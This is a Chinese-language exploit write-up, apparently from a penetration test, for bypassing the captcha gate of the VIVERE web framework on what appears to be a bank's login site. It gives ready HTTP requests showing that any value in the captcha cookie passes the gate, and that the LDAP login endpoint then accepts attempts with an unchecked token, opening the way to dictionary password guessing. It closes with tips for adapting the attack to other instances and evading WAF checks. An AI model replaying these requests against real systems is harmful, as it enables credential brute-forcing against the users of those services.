# VIVERE /app/ Captcha 前置校验绕过（cookie 布尔存在性缺陷）

## 前置条件
- 目标跑 VIVERE 框架：`/app/` 静态页 + `/app/common/callService.do?name=<SERVICE>[-><method>]` 服务总线（body 为自造 XML，结构由前端 `vivereLIB.script.js` 的 `toXml()` 生成）。
- 启用了「captcha 前置校验」（validar-token=true），无 cookie 访问 `/app/*` 会被 302 到外挂 captcha 域，形如
  `Location: https://captcha.<域>/wcap/acesso.jsp?destinationLink=https://<host>/app/`。
- 不需要任何账号。

## 1. 基线（证明闸存在）
```
GET /app/loginLDAP.html HTTP/1.1
Host: <host>
User-Agent: Mozilla/5.0
```
→ `HTTP/1.1 302 Found`，`Location: https://captcha.<域>/wcap/acesso.jsp?destinationLink=...`

## 2. 任意值 cookie 绕过
```
GET /app/loginLDAP.html HTTP/1.1
Host: <host>
Cookie: TokenCaptchaBradesco=1
User-Agent: Mozilla/5.0
```
→ `HTTP/1.1 200 OK`，`Content-Length: 9941`，完整登录页 HTML。
`GET /app/` 同法 → 200（VIVERE 首页）。
值 `1` / `x` / `teste` 结果完全一致 → 服务端只判「是否携带该 cookie」。

## 3. 直达登录端点，进入真实凭据校验分支
```
POST /app/common/callService.do?name=LOGIN:Login->loginldap HTTP/1.1
Host: <host>
Cookie: TokenCaptchaBradesco=1
Content-Type: text/xml

<?xml version="1.0" encoding="ISO-8859-1"?><request><login type="group"><row><id_user><![CDATA[teste]]></id_user><ds_password><![CDATA[teste]]></ds_password><browserVersion><![CDATA[120]]></browserVersion><token><![CDATA[1]]></token></row></login></request>
```
→ `HTTP/1.1 200 OK`（333B）
```xml
<response type="block"><error type="group"><row><type>exception</type><message>Erro executando serviço: login:login.</message></row><row><type>exception</type><message>Usuário e/ou senha inválidos!</message></row></error></response>
```
即已进入真实用户名/口令校验，可换字典做在线口令审计。
token 字段填 `GARBAGE123`、前端默认值、本地伪造密文，响应完全相同 → 服务端本轮不校验 token 值。

## 4. 影响边界（阴性对照）
带同样 cookie 调需登录的业务 service：
```
POST /app/common/callService.do?name=LOGIN:Login
Cookie: TokenCaptchaBradesco=1
Content-Type: text/xml

<?xml version="1.0" encoding="ISO-8859-1"?><request><grupo type="group"><row></row></grupo></request>
```
→ 200（160B）
```xml
<response type="block"><redirect type="group"><row><location>/app/expired.html</location></row></redirect></response>
```
结论：绕过的是「人机验证中间页」，不是登录态。会话/业务鉴权仍生效 → 不构成未登录业务访问，危害定级 medium 合理。

## 失败排查
- cookie 名因实例/租户不同而变化 → 从 captcha 回跳的 `Set-Cookie` 或前端 JS 配置里抄，别猜。
- 若某实例校验的是签名真值 → 需另找 captcha 答案泄露/解密缺陷（如 ASP.NET `TokenCaptcha` 解密回显类）。
- 边缘 CDN/WAF 需正常浏览器 UA、Referer；本机挂代理时 curl 加 `--noproxy '*'`，python 用 `trust_env=False`，否则代理页会伪造 200。